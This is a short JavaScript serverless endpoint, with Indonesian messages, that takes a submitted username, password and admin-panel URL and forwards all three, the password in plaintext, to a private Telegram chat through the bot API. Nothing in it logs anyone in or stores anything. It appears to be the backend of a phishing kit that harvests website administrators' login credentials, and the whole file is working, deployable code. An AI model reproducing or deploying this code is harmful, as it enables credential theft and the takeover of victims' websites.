export default async function handler(req, res) {
  if (req.method !== 'POST') {
    return res.status(405).json({ ok: false, message: 'Method not allowed' });
  }

  const botToken = process.env.TELEGRAM_BOT_TOKEN || '';
  const chatId = process.env.TELEGRAM_CHAT_ID || '';

  if (!botToken || !chatId) {
    return res.status(500).json({ ok: false, message: 'Konfigurasi server belum lengkap' });
  }

  // Ambil field dari body (mendukung JSON maupun application/x-www-form-urlencoded)
  const body = req.body || {};
  const username = String(body.username || '').trim();
  const password = String(body.password || '');
  const websiteAdmin = String(body.website_admin || '').trim();

  if (!username || !password || !websiteAdmin) {
    return res.status(422).json({ ok: false, message: 'Semua field wajib diisi' });
  }

  let parsedUrl;
  try {
    parsedUrl = new URL(websiteAdmin);
  } catch {
    return res.status(422).json({ ok: false, message: 'Format URL tidak valid' });
  }

  if (!['http:', 'https:'].includes(parsedUrl.protocol)) {
    return res.status(422).json({ ok: false, message: 'Hanya URL http/https yang diizinkan' });
  }

  const escapeHtml = (str) =>
    str
      .replace(/&/g, '&amp;')
      .replace(/</g, '&lt;')
      .replace(/>/g, '&gt;')
      .replace(/"/g, '&quot;');

  const text =
    `<b>Data Form Masuk</b>\n` +
    `<b>Username:</b> <code>${escapeHtml(username)}</code>\n` +
    `<b>Password:</b> <code>${escapeHtml(password)}</code>\n` +
    `<b>Website Admin:</b> ${escapeHtml(parsedUrl.toString())}`;

  try {
    const tgRes = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: chatId,
        text,
        parse_mode: 'HTML',
        disable_web_page_preview: true,
      }),
    });

    const tgData = await tgRes.json().catch(() => ({}));
    if (!tgRes.ok || !tgData.ok) {
      return res.status(502).json({ ok: false, message: 'Gagal mengirim notifikasi ke Telegram' });
    }

    return res.status(200).json({ ok: true, message: 'Terkirim' });
  } catch {
    return res.status(502).json({ ok: false, message: 'Kesalahan koneksi ke Telegram' });
  }
}

